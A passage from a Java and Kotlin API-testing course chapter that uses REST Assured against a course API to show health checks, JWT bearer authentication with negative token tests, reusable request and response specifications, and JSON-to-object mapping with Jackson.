The simplest useful API test is a **health check**: before anything else, you check that the service answers and that the database is connected. If this test fails, there is no point in running the other 200.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class HealthCheckTest {

    static final String BASE_URI = "https://apps.qualiadept.eu";
    static final String BASE_PATH = "/hapifyme/api/v1";

    @Test
    void healthEndpointReportsHealthyDatabase() {
        given()
            .baseUri(BASE_URI)
            .basePath(BASE_PATH)
            .accept(ContentType.JSON)
        .when()
            .get("/health")
        .then()
            .statusCode(200)
            .contentType(ContentType.JSON)
            .body("success", equalTo(true))
            .body("data.status", equalTo("healthy"))
            .body("data.database", equalTo("connected"))
            .time(lessThan(2000L));
    }
}

```

The Java run:

```text
└─ HealthCheckTest
   ├─ healthEndpointReportsHealthyDatabase() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

The same test in Kotlin, with Kotest and the REST Assured extensions:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo
import org.hamcrest.Matchers.lessThan

const val BASE_URI = "https://apps.qualiadept.eu"
const val BASE_PATH = "/hapifyme/api/v1"

class HealthCheckSpec : FunSpec({

    test("health endpoint reports a healthy database") {
        Given {
            baseUri(BASE_URI)
            basePath(BASE_PATH)
            accept(ContentType.JSON)
        } When {
            get("/health")
        } Then {
            statusCode(200)
            contentType(ContentType.JSON)
            body("success", equalTo(true))
            body("data.status", equalTo("healthy"))
            body("data.database", equalTo("connected"))
            time(lessThan(2000L))
        }
    }
})

```

The Kotlin run:

```text
└─ HealthCheckSpec
   ├─ health endpoint reports a healthy database ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

> 💡 Did you know? The online servers we used to run the examples (Compiler Explorer for Java 21 and Kotlin Playground for Kotlin 2.0.21) have no REST Assured, JUnit or Kotest, and they cannot reach hapifyMe. To show you real results, not invented ones, we worked in two steps. First, we sent the requests **live** to hapifyMe and recorded the exact responses (codes, bodies, times). Then we wrote a QualiAdept mini-REST-Assured that answers with those recordings and imitates exactly the API used here (`given`, `body`, `statusCode`, `extract`, specifications, schema). The test code you see was compiled and run on Java 21 and Kotlin 2.0.21, and the outputs are the ones we got. In your Maven project, the same tests run with the real REST Assured, directly against hapifyMe.

### 2.3 What happens, step by step

Let's read the Java test line by line, as a real request:

1. **`given()`** starts building the request.
2. **`.baseUri(...)` and `.basePath(...)`** set the address: `https://apps.qualiadept.eu` + `/hapifyme/api/v1`.
3. **`.accept(ContentType.JSON)`** sends the `Accept: application/json` header.
4. **`.when().get("/health")`** sends the `GET` request to `.../api/v1/health`.
5. **`.then()`** starts the checks on the response.
6. **`.statusCode(200)`** checks the status code.
7. **`.contentType(ContentType.JSON)`** checks the `Content-Type` header (`application/json; charset=utf-8` matches).
8. **`.body("data.status", equalTo("healthy"))`** navigates the JSON with a path (`data` → `status`) and compares the value with a Hamcrest *matcher*.
9. **`.time(lessThan(2000L))`** checks that the response arrived in under 2 seconds.

The paths in `body(...)` use the **GPath** syntax (inherited from Groovy): the dot goes down into objects, `[0]` picks an element from a list, and `data.size()` gives you the number of elements. The matchers come from the **Hamcrest** library: `equalTo`, `notNullValue`, `containsString`, `hasKey`, `hasItem`, `lessThan`, `startsWith` and many more.

| What you check | REST Assured method | Example |
|---|---|---|
| the status code | `statusCode(...)` | `statusCode(201)` |
| the content type | `contentType(...)` | `contentType(ContentType.JSON)` |
| a header | `header(name, matcher)` | `header("Content-Type", containsString("json"))` |
| a body field | `body(path, matcher)` | `body("data.id", notNullValue())` |
| several fields | `body(path1, m1, path2, m2)` | `body("data.body", equalTo("x"), "data.is_edited", equalTo(true))` |
| the response time | `time(matcher)` | `time(lessThan(800L))` |
| a value for the next step | `extract().path(path)` | `extract().path("data.token")` |

#### ⚔️ Compare Java vs. Kotlin

| Aspect | ☕ Java (classic REST Assured) | 🟣 Kotlin (`kotlin-extensions`) |
|---|---|---|
| Structure | method chain: `given().….when().….then().…` | blocks: `Given { } When { } Then { }` |
| Why capitals | — | `when` is a reserved word in Kotlin |
| Imports | `import static io.restassured.RestAssured.given;` | `import io.restassured.module.kotlin.extensions.Given` (and `When`, `Then`, `Extract`) |
| Extracting a value | `.extract().path("data.token")` | `Extract { path("data.token") }` with the type declared: `val token: String = …` |
| Readability | long chains, dot at the start of the line | every block is a clear section |

#### 🕵️ The Tester's Eye: the health test runs first

In real pipelines, the health check runs **before** the rest of the suite, as a "gatekeeper". If `/health` answers `503` or `database: "disconnected"`, you don't run the 200 tests that would all fail with confusing messages. You report a single clear problem: "the test environment is not available". You will see in Session 8 how to set this up in GitHub Actions.

#### 🧪 Reflection exercise

Our test checks `data.database` = `"connected"`, but it doesn't check `data.latency_ms`. Would an assertion on this field make sense? What threshold would you choose, and what risk would a too-strict threshold bring?


---

### ⚡ Mini-Lab Ch. 2: API Healthcheck Assertion (isHealthOk)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch2"
  :title="jvm_s6_ch2_title"
  :description="jvm_s6_ch2_description"
  :initial-java="jvm_s6_ch2_initialJava"
  :initial-kotlin="jvm_s6_ch2_initialKotlin"
  :java-solution="jvm_s6_ch2_javaSolution"
  :kotlin-solution="jvm_s6_ch2_kotlinSolution"
  :hint="jvm_s6_ch2_hint"
  :test-cases="jvm_s6_ch2_tests"
/>

---

## **Chapter 3: Authentication – tokens, headers and negative tests 🔐**

**🧠 Perspective**

In the QA Manual (Session 9) you saved a token in a Postman environment variable and used it in the following requests. Here we do the same thing in code: we get the token through a login, extract it from the response and pass it on. But just as important as the "happy" flow is the negative one: an API that accepts requests without a token, or with a wrong one, has a security defect, not just a bug.

### 3.1 The JWT authentication flow

hapifyMe uses **JWT** tokens (JSON Web Token) sent in the `Authorization` header, with the **Bearer** scheme: `Authorization: Bearer eyJhbGciOi…`. The token is obtained at registration (`POST /auth/register`) or at login (`POST /auth/login`) and is valid for 30 days (`expires_in: 2592000` seconds).

![Fig. 5 — The JWT token authentication flow](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig05_token_flow.png)

*Fig. 5 — The JWT token authentication flow:*

- **The top steps:** login with e-mail and password → `200` response with `data.token` → the `Authorization: Bearer …` header → `GET /auth/me` returns the profile.
- **The table at the bottom:** what hapifyMe returned live for wrong headers.
- **Note the row with lowercase `bearer`:** the server accepted it (`200`). That is correct behaviour, because the HTTP standard (RFC 7235) says the authentication scheme name is case-insensitive.
- **The closed account** gets `403`, not `401`: the user is identified, but is no longer allowed.

![Photo 3 — Padlock and key: the token is the temporary key you receive after login](/images/sessions/java-kotlin-for-testing/photos/jk_s6_padlock.jpg)

*Photo 3 — Padlock and key: the token is the temporary key you receive after login. Source: Shillings1005, Wikimedia Commons, licence CC BY-SA 4.0*

### 3.2 Negative tests: no token, wrong token, wrong header

We start with what must not work. A good negative test checks **both the code and the message**: a `401` with the wrong message can hide a problem.

```java
package eu.qualiadept.jvm.s6.api;

import org.junit.jupiter.api.Test;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class AuthNegativeTest {

    static final String URI = "https://apps.qualiadept.eu";
    static final String PATH = "/hapifyme/api/v1";

    @Test
    void meWithoutTokenIs401() {
        given().baseUri(URI).basePath(PATH)
        .when().get("/auth/me")
        .then()
            .statusCode(401)
            .body("success", equalTo(false))
            .body("message", containsString("Missing Bearer token"));
    }

    @Test
    void bearerWithoutSpaceIs401() {
        given().baseUri(URI).basePath(PATH)
            .header("Authorization", "Bearer" + "eyJhbGciOiJIUzI1NiJ9.abc.def")
        .when().get("/auth/me")
        .then()
            .statusCode(401);
    }

    @Test
    void invalidTokenIs401() {
        given().baseUri(URI).basePath(PATH)
            .auth().oauth2("abc.def.ghi")
        .when().get("/auth/me")
        .then()
            .statusCode(401)
            .body("message", equalTo("Unauthorized: Invalid or expired token"));
    }
}

```

```text
└─ AuthNegativeTest
   ├─ bearerWithoutSpaceIs401() ✔
   ├─ invalidTokenIs401() ✔
   ├─ meWithoutTokenIs401() ✔
Tests run: 3, Failures: 0, Errors: 0, Skipped: 0
```

Notice two details in the code:

- **`.auth().oauth2(token)`** is the REST Assured shortcut for the `Authorization: Bearer <token>` header. The name comes from the OAuth 2.0 standard, which defined the Bearer scheme.
- **The `bearerWithoutSpaceIs401` test** reproduces a real and very common mistake in automation code: `"Bearer" + token`, without a space. The server doesn't recognise the header and answers `401`, with the same message as when the header is missing altogether.

In Kotlin, the four wrong variants become a single parametrised test, with `withData` from Session 5:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.datatest.withData
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.startsWith

data class BadHeader(val label: String, val value: String?) {
    override fun toString() = label
}

class AuthNegativeSpec : FunSpec({

    val badHeaders = listOf(
        BadHeader("no Authorization header", null),
        BadHeader("Bearer without space", "Bearer" + "eyJhbGciOiJIUzI1NiJ9.abc.def"),
        BadHeader("Basic instead of Bearer", "Basic dXNlcjpwYXNz"),
        BadHeader("unknown token", "Bearer abc.def.ghi"),
    )

    context("GET /auth/me rejects a bad Authorization header") {
        withData(badHeaders) { bad ->
            Given {
                baseUri("https://apps.qualiadept.eu")
                basePath("/hapifyme/api/v1")
                if (bad.value != null) header("Authorization", bad.value) else this
            } When {
                get("/auth/me")
            } Then {
                statusCode(401)
                body("message", startsWith("Unauthorized"))
            }
        }
    }
})

```

```text
└─ AuthNegativeSpec
   ├─ GET /auth/me rejects a bad Authorization header -- no Authorization header ✔
   ├─ GET /auth/me rejects a bad Authorization header -- Bearer without space ✔
   ├─ GET /auth/me rejects a bad Authorization header -- Basic instead of Bearer ✔
   ├─ GET /auth/me rejects a bad Authorization header -- unknown token ✔
Tests run: 4, Failures: 0, Errors: 0, Skipped: 0
```

### 3.3 The full flow: register → login → profile

Now the positive scenario, which links three requests. The `data.token` value from the login response is **extracted** and used in the next request. This is the pattern you will use in almost every authenticated API test.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.http.ContentType;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

class LoginFlowTest {

    static final String URI = "https://apps.qualiadept.eu";
    static final String PATH = "/hapifyme/api/v1";

    @Test
    void registerThenLoginThenReadProfile() {
        String email = "qa.jk.s6." + System.nanoTime() + "@qualiadept.eu";

        given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Sesiunea6",
                         "email", email, "password", "QaS6pass2026"))
        .when().post("/auth/register")
        .then()
            .statusCode(201)
            .body("data.token_type", equalTo("Bearer"))
            .body("data.expires_in", equalTo(2592000));

        String token = given().baseUri(URI).basePath(PATH).contentType(ContentType.JSON)
            .body(Map.of("log_email", email, "log_password", "QaS6pass2026"))
        .when().post("/auth/login")
        .then()
            .statusCode(200)
            .body("data.token", notNullValue())
            .extract().path("data.token");

        given().baseUri(URI).basePath(PATH)
            .auth().oauth2(token)
        .when().get("/auth/me")
        .then()
            .statusCode(200)
            .body("data.user.email", equalTo(email))
            .body("data.user.username", equalTo("qa_sesiunea6"))
            .body("data.user.counts", hasKey("unread_messages"));

        System.out.println("token starts with: " + token.substring(0, 20) + "...");
    }
}

```

```text
└─ LoginFlowTest
token starts with: eyJhbGciOiJIUzI1NiJ9...
   ├─ registerThenLoginThenReadProfile() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import org.hamcrest.Matchers.equalTo

class LoginFlowSpec : FunSpec({

    val email = "qa.jk.s6.${System.nanoTime()}@qualiadept.eu"

    test("register, log in and read the profile with the token") {
        Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Sesiunea6",
                       "email" to email, "password" to "QaS6pass2026"))
        } When {
            post("/auth/register")
        } Then {
            statusCode(201)
        }

        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            contentType(ContentType.JSON)
            body(mapOf("log_email" to email, "log_password" to "QaS6pass2026"))
        } When {
            post("/auth/login")
        } Then {
            statusCode(200)
        } Extract {
            path("data.token")
        }

        val username: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1")
            auth().oauth2(token)
        } When {
            get("/auth/me")
        } Then {
            statusCode(200)
            body("data.user.email", equalTo(email))
        } Extract {
            path("data.user.username")
        }

        username shouldBe "qa_sesiunea6"
        println("token starts with: ${token.take(20)}...")
    }
})

```

```text
└─ LoginFlowSpec
token starts with: eyJhbGciOiJIUzI1NiJ9...
   ├─ register, log in and read the profile with the token ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

A few things we learned from the real responses:

| Observation | What it means for the test |
|---|---|
| `POST /auth/register` returns **201** and a token straight away | you can skip the login in tests that only need a new user |
| `username` is generated from the name: "QA Sesiunea6" → `qa_sesiunea6` | the business rule deserves its own test (diacritics? duplicate names?) |
| login uses the `log_email` and `log_password` fields, not `email`/`password` | field names differ between endpoints: read the documentation, don't guess |
| `expires_in` = 2,592,000 s (30 days) | a token-expiry test isn't practical live; you test it with a specially generated token |

#### 💡 QualiAdept Analogy: "The festival wristband"

At the entrance to a festival you show your ticket once (the login) and get a wristband (the token). From then on, at every stage you just show the wristband. The organisers don't ask who you are any more; they only check that the wristband is valid and hasn't expired. A security test checks exactly that: that security stops someone with no wristband, with a fake one, or with the wristband of someone who was thrown out (the closed account, `403`).

### 3.4 Where to keep credentials

In the course examples the password is written in the code, so it is easy to follow. In a real project you never put it there:

- **Locally:** environment variables (`System.getenv("HAPIFY_PASSWORD")`) or a `.env` file excluded from Git through `.gitignore`.
- **In CI:** the pipeline secrets (Session 8: `secrets.HAPIFY_PASSWORD` in GitHub Actions).
- **The token:** don't print it in full in logs. Look at the output above: we printed only the first 20 characters (`eyJhbGciOiJIUzI1NiJ9...`).

> 💡 Did you know? The first segment of a JWT, `eyJhbGciOiJIUzI1NiJ9`, is not encrypted, only Base64-encoded. Decoded, it means `{"alg":"HS256"}`: the signature algorithm. The second part contains the user's data (also unencrypted), and the third one is the signature. That is why a JWT must never contain passwords or sensitive data.

#### ⚔️ Compare Java vs. Kotlin

| Aspect | ☕ Java | 🟣 Kotlin |
|---|---|---|
| Bearer token | `.auth().oauth2(token)` | `auth().oauth2(token)` inside the `Given` block |
| Extraction | `.extract().path("data.token")` → `String` (type inferred from the assignment) | `Extract { path("data.token") }` with `val token: String` |
| Several negative cases | separate methods or `@ParameterizedTest` | `withData(listOf(...))` with a `data class` for each case |
| Unique e-mail | `"qa." + System.nanoTime() + "@qualiadept.eu"` | `"qa.${System.nanoTime()}@qualiadept.eu"` (string template) |

#### 🕵️ The Tester's Eye: 401 or 403?

The two codes are often confused, by developers too. **401 Unauthorized** means "I don't know who you are" (the token is missing or invalid). **403 Forbidden** means "I know who you are, but you're not allowed" (someone else's post, a closed account). hapifyMe uses them correctly: `GET /auth/me` without a token gives `401`, `DELETE` on someone else's post gives `403`. If on a project you see `403` for a missing token or `401` for a forbidden resource, report it: the client (the mobile app, the frontend) will handle the error wrongly, for example by logging the user out when it shouldn't.

#### 🧪 Reflection exercise

Our list of wrong headers has four cases. What other variants should a tester try? Think of an expired token, a valid token with one character changed in the signature, two `Authorization` headers in the same request, and a very long token.


---

### ⚡ Mini-Lab Ch. 3: Bearer JWT Header Builder (buildBearerHeader)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch3"
  :title="jvm_s6_ch3_title"
  :description="jvm_s6_ch3_description"
  :initial-java="jvm_s6_ch3_initialJava"
  :initial-kotlin="jvm_s6_ch3_initialKotlin"
  :java-solution="jvm_s6_ch3_javaSolution"
  :kotlin-solution="jvm_s6_ch3_kotlinSolution"
  :hint="jvm_s6_ch3_hint"
  :test-cases="jvm_s6_ch3_tests"
/>

---

## **Chapter 4: Reusable specifications – write once, use everywhere ♻️**

**🧠 Perspective**

After three chapters, our tests repeat the same four lines: `baseUri`, `basePath`, `contentType`, `oauth2(token)`. In Session 4 you learned that duplication is a sign that an abstraction is missing. REST Assured has **specifications** for this: objects that describe, once, what a request or a response has in common.

### 4.1 `RequestSpecification` and `ResponseSpecification`

A **request specification** gathers everything you usually send: the address, the content type, the headers, the token. A **response specification** gathers what you usually expect: the status code, the content type, `success: true` and a maximum time. You build them with `RequestSpecBuilder` and `ResponseSpecBuilder`, then apply them with `.spec(...)`.

![Fig. 6 — Reusable specs: write once, use in 50 tests](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig06_specs.png)

*Fig. 6 — Reusable specs: write once, use in 50 tests:*

- **Top left, `RequestSpecBuilder`:** the base address, `Content-Type: JSON` and the `Authorization: Bearer` header.
- **Bottom left, `ResponseSpecBuilder`:** the status code, JSON with `success = true` and a time under 2000 ms.
- **On the right, the tests:** each one asks only for the right specification and adds its own checks.
- **The bottom line:** if the environment URL or the SLA changes, you edit one file, not 50.

```java
package eu.qualiadept.jvm.s6.api;

import io.restassured.builder.RequestSpecBuilder;
import io.restassured.builder.ResponseSpecBuilder;
import io.restassured.http.ContentType;
import io.restassured.specification.RequestSpecification;
import io.restassured.specification.ResponseSpecification;
import org.junit.jupiter.api.BeforeAll;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.hamcrest.Matchers.*;

final class HapifySpecs {
    private HapifySpecs() {}

    static RequestSpecification anonymous() {
        return new RequestSpecBuilder()
            .setBaseUri("https://apps.qualiadept.eu")
            .setBasePath("/hapifyme/api/v1")
            .setContentType(ContentType.JSON)
            .setAccept(ContentType.JSON)
            .build();
    }

    static RequestSpecification authenticated(String token) {
        return new RequestSpecBuilder()
            .setBaseUri("https://apps.qualiadept.eu")
            .setBasePath("/hapifyme/api/v1")
            .setContentType(ContentType.JSON)
            .addHeader("Authorization", "Bearer " + token)
            .build();
    }

    static ResponseSpecification okJson(int status) {
        return new ResponseSpecBuilder()
            .expectStatusCode(status)
            .expectContentType(ContentType.JSON)
            .expectBody("success", equalTo(true))
            .expectResponseTime(lessThan(2000L))
            .build();
    }
}

class SpecsTest {

    static String token;

    @BeforeAll
    static void login() {
        String email = "qa.specs." + System.nanoTime() + "@qualiadept.eu";
        token = given().spec(HapifySpecs.anonymous())
            .body(Map.of("first_name", "QA", "last_name", "Specs", "email", email, "password", "QaS6pass2026"))
        .when().post("/auth/register")
        .then().spec(HapifySpecs.okJson(201))
            .extract().path("data.token");
    }

    @Test
    void profileUsesSharedSpecs() {
        given().spec(HapifySpecs.authenticated(token))
        .when().get("/auth/me")
        .then().spec(HapifySpecs.okJson(200))
            .body("data.user.username", equalTo("qa_specs"));
    }

    @Test
    void healthUsesSharedSpecs() {
        given().spec(HapifySpecs.anonymous())
        .when().get("/health")
        .then().spec(HapifySpecs.okJson(200));
    }
}

```

```text
└─ SpecsTest
   ├─ healthUsesSharedSpecs() ✔
   ├─ profileUsesSharedSpecs() ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

In Kotlin, `HapifySpecs` becomes an `object` (singleton) with functions, and the shared setup lives in a private `base()` function:

```kotlin
package eu.qualiadept.jvm.s6.api

import io.kotest.core.spec.style.FunSpec
import io.restassured.builder.RequestSpecBuilder
import io.restassured.builder.ResponseSpecBuilder
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When
import io.restassured.specification.RequestSpecification
import io.restassured.specification.ResponseSpecification
import org.hamcrest.Matchers.equalTo
import org.hamcrest.Matchers.lessThan

object HapifySpecs {
    private fun base() = RequestSpecBuilder()
        .setBaseUri("https://apps.qualiadept.eu")
        .setBasePath("/hapifyme/api/v1")
        .setContentType(ContentType.JSON)

    fun anonymous(): RequestSpecification = base().build()

    fun authenticated(token: String): RequestSpecification =
        base().addHeader("Authorization", "Bearer $token").build()

    fun okJson(status: Int): ResponseSpecification = ResponseSpecBuilder()
        .expectStatusCode(status)
        .expectContentType(ContentType.JSON)
        .expectBody("success", equalTo(true))
        .expectResponseTime(lessThan(2000L))
        .build()
}

class SpecsSpec : FunSpec({

    lateinit var token: String

    beforeSpec {
        token = Given {
            spec(HapifySpecs.anonymous())
            body(mapOf("first_name" to "QA", "last_name" to "Specs",
                       "email" to "qa.specs.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When {
            post("/auth/register")
        } Then {
            spec(HapifySpecs.okJson(201))
        } Extract {
            path("data.token")
        }
    }

    test("profile uses the shared specs") {
        Given { spec(HapifySpecs.authenticated(token)) } When { get("/auth/me") } Then {
            spec(HapifySpecs.okJson(200))
            body("data.user.username", equalTo("qa_specs"))
        }
    }

    test("health uses the shared specs") {
        Given { spec(HapifySpecs.anonymous()) } When { get("/health") } Then { spec(HapifySpecs.okJson(200)) }
    }
})

```

```text
└─ SpecsSpec
   ├─ profile uses the shared specs ✔
   ├─ health uses the shared specs ✔
Tests run: 2, Failures: 0, Errors: 0, Skipped: 0
```

### 4.2 What goes into a specification and what doesn't

| In the specification (common to all tests) | In the test (specific to the scenario) |
|---|---|
| the base address, the API path | the endpoint path (`/posts/{id}`) |
| `Content-Type`, `Accept` | the request body |
| the token, through `authenticated(token)` | the query parameters (`?page=2`) |
| the expected status code, `success: true` | the concrete values in the body (`data.body`) |
| the time threshold (SLA) | the business assertions |

A practical rule: if a check appears in more than three tests, move it into the specification. If it appears in only one, leave it in the test, so it is clear what that test checks.

### 4.3 From specifications to an API client

In a bigger framework, specifications are the first step towards an **API client**: a class with business-named methods (`login(email, password)`, `createPost(text)`, `deletePost(id)`) that hide the HTTP details. Tests then become sentences: "I create a post, I delete it, I check that it no longer exists". We will build this layer in the final project, in Session 8, on top of `HapifySpecs`. In this session we deliberately stay at the REST Assured level, so you can see exactly what is sent and what is checked.

#### 💡 QualiAdept Analogy: "The stamp on the envelope"

An office that sends hundreds of letters a day doesn't write the sender's address by hand on every envelope. It has a stamp. The specification is the stamp: in one move you apply everything that is common, and you write by hand only what differs in each letter (the recipient, the content).

#### ⚔️ Compare Java vs. Kotlin

| Aspect | ☕ Java | 🟣 Kotlin |
|---|---|---|
| Container for specifications | `final` class with a private constructor and `static` methods | `object HapifySpecs` |
| Shared code | duplicated in `anonymous()` and `authenticated()` (or a private method) | `private fun base() = RequestSpecBuilder()…` |
| Setup once per class | `@BeforeAll static void login()` | `beforeSpec { }` |
| Variable initialised later | `static String token;` field | `lateinit var token: String` |

#### 🕵️ The Tester's Eye: a specification can hide a check

The `okJson(201)` specification also checks `success: true` and a time under 2 seconds. That is convenient, but when a test fails, the message comes from the specification, not from the test. When you read an error report, look at the specification in use too. And when you change it (for example, you lower the time threshold), run the whole suite: you are really changing 50 tests at once.

#### 🧪 Reflection exercise

What would happen if `HapifySpecs.authenticated(token)` were built only once, as a static constant, with the first user's token? Think of tests run in parallel and of a test that closes the account.


---

### ⚡ Mini-Lab Ch. 4: Versioned API Route (buildApiRoute)

<JavaKotlinCompiler
  challenge-id="jvm-s6-ch4"
  :title="jvm_s6_ch4_title"
  :description="jvm_s6_ch4_description"
  :initial-java="jvm_s6_ch4_initialJava"
  :initial-kotlin="jvm_s6_ch4_initialKotlin"
  :java-solution="jvm_s6_ch4_javaSolution"
  :kotlin-solution="jvm_s6_ch4_kotlinSolution"
  :hint="jvm_s6_ch4_hint"
  :test-cases="jvm_s6_ch4_tests"
/>

---

## **Chapter 5: From JSON to objects – serialisation with Jackson, Gson and kotlinx.serialization 🔄**

**🧠 Perspective**

In Session 4 you built records (Java) and data classes (Kotlin) for test payloads. Now we connect them to the API: a JSON response becomes, automatically, an object you work with in a typed way (`post.addedBy().username()`), and an object becomes, automatically, the JSON body of a request. This process is called **serialisation** (object → JSON) and **deserialisation** (JSON → object).

### 5.1 Why objects and not paths?

So far we have checked fields with paths: `body("data.added_by.username", equalTo("qa_records"))`. That is perfect for two or three checks. When a test works a lot with a response (compares it with another one, passes it on, checks ten fields), a typed object is safer: the compiler tells you if you misspelled a name, and the IDE completes the fields for you.

![Fig. 7 — From JSON to object: record (Java) and data class (Kotlin)](/images/sessions/java-kotlin-for-testing/jk_s6_en/fig08_mapping.png)

*Fig. 7 — From JSON to object: record (Java) and data class (Kotlin):*

- **On the left, the real JSON** of a hapifyMe post, with `snake_case` names (`added_by`, `likes_count`, `is_edited`).
- **On the right, the object**, with Java/Kotlin-style names (`addedBy`, `likesCount`, `edited`), connected through `@JsonProperty`.
- **The grey fields** (`time_ago`, `user_context`, `poll` and others) have no counterpart in the object.
- **Without `@JsonIgnoreProperties(ignoreUnknown = true)`**, Jackson throws `UnrecognizedPropertyException` for them.

### 5.2 Deserialising into a record and into a data class

REST Assured automatically detects the JSON library in the project. With Jackson on the classpath, `jsonPath().getObject("data", Post.class)` turns the `data` object of the response into a record. And `.body(new NewPost("..."))` goes the other way: it turns the record into JSON.

```java
package eu.qualiadept.jvm.s6.api;

import com.fasterxml.jackson.annotation.JsonIgnoreProperties;
import com.fasterxml.jackson.annotation.JsonProperty;
import io.restassured.http.ContentType;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import java.util.Map;

import static io.restassured.RestAssured.given;
import static org.junit.jupiter.api.Assertions.*;

@JsonIgnoreProperties(ignoreUnknown = true)
record Author(String username, String name) {}

@JsonIgnoreProperties(ignoreUnknown = true)
record Post(
    int id,
    String body,
    @JsonProperty("added_by") Author addedBy,
    @JsonProperty("likes_count") int likesCount,
    @JsonProperty("is_edited") boolean edited) {}

record NewPost(String body) {}

class PostMappingTest {

    String token;

    @BeforeEach
    void login() {
        token = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .body(Map.of("first_name", "QA", "last_name", "Records",
                         "email", "qa.rec." + System.nanoTime() + "@qualiadept.eu", "password", "QaS6pass2026"))
            .post("/auth/register")
            .then().statusCode(201)
            .extract().path("data.token");
    }

    @Test
    void createdPostMapsToRecord() {
        Post post = given().baseUri("https://apps.qualiadept.eu").basePath("/hapifyme/api/v1")
            .contentType(ContentType.JSON)
            .auth().oauth2(token)
            .body(new NewPost("My first RestAssured test #qualiadept"))
        .when()
            .post("/posts")
        .then()
            .statusCode(201)
            .extract().jsonPath().getObject("data", Post.class);

        System.out.println(post);
        assertEquals("My first RestAssured test #qualiadept", post.body());
        assertEquals("qa_records", post.addedBy().username());
        assertEquals(0, post.likesCount());
        assertFalse(post.edited());
    }
}

```

```text
└─ PostMappingTest
Post[id=101, body=My first RestAssured test #qualiadept, addedBy=Author[username=qa_records, name=QA Records], likesCount=0, edited=false]
   ├─ createdPostMapsToRecord() ✔
Tests run: 1, Failures: 0, Errors: 0, Skipped: 0
```

The same thing in Kotlin, with data classes. For Jackson to be able to build a data class (which has no no-argument constructor), the project needs the `jackson-module-kotlin` module. To be sure REST Assured uses it, give it, once, when the suite starts, an `ObjectMapper` created by the module (snippet checked against the official documentation):

```kotlin
import com.fasterxml.jackson.module.kotlin.jacksonObjectMapper
import io.restassured.RestAssured
import io.restassured.config.ObjectMapperConfig
import io.restassured.config.RestAssuredConfig

// for example in a shared beforeSpec or in the Kotest project configuration
RestAssured.config = RestAssuredConfig.config().objectMapperConfig(
    ObjectMapperConfig.objectMapperConfig().jackson2ObjectMapperFactory { _, _ -> jacksonObjectMapper() }
)
```

```kotlin
package eu.qualiadept.jvm.s6.api

import com.fasterxml.jackson.annotation.JsonIgnoreProperties
import com.fasterxml.jackson.annotation.JsonProperty
import io.kotest.core.spec.style.FunSpec
import io.kotest.matchers.shouldBe
import io.restassured.http.ContentType
import io.restassured.module.kotlin.extensions.Extract
import io.restassured.module.kotlin.extensions.Given
import io.restassured.module.kotlin.extensions.Then
import io.restassured.module.kotlin.extensions.When

@JsonIgnoreProperties(ignoreUnknown = true)
data class Author(val username: String, val name: String)

@JsonIgnoreProperties(ignoreUnknown = true)
data class Post(
    val id: Int,
    val body: String,
    @JsonProperty("added_by") val addedBy: Author,
    @JsonProperty("likes_count") val likesCount: Int,
    @JsonProperty("is_edited") val edited: Boolean,
)

data class NewPost(val body: String)

class PostMappingSpec : FunSpec({

    test("a created post maps to a data class") {
        val token: String = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            body(mapOf("first_name" to "QA", "last_name" to "Records",
                       "email" to "qa.rec.${System.nanoTime()}@qualiadept.eu", "password" to "QaS6pass2026"))
        } When { post("/auth/register") } Then { statusCode(201) } Extract { path("data.token") }

        val post = Given {
            baseUri("https://apps.qualiadept.eu"); basePath("/hapifyme/api/v1"); contentType(ContentType.JSON)
            auth().oauth2(token)
            body(NewPost("My first RestAssured test #qualiadept"))
        } When {
            post("/posts")
        } Then {
            statusCode(201)
        } Extract {
            jsonPath().getObject("data", Post::class.java)
        }

        println(post)
        post.addedBy.username shouldBe "qa_records"
        post.likesCount shouldBe 0
        post.edited shouldBe false
        post.copy(body = "edited locally") shouldBe post.copy(body = "edited locally")
    }
})

```

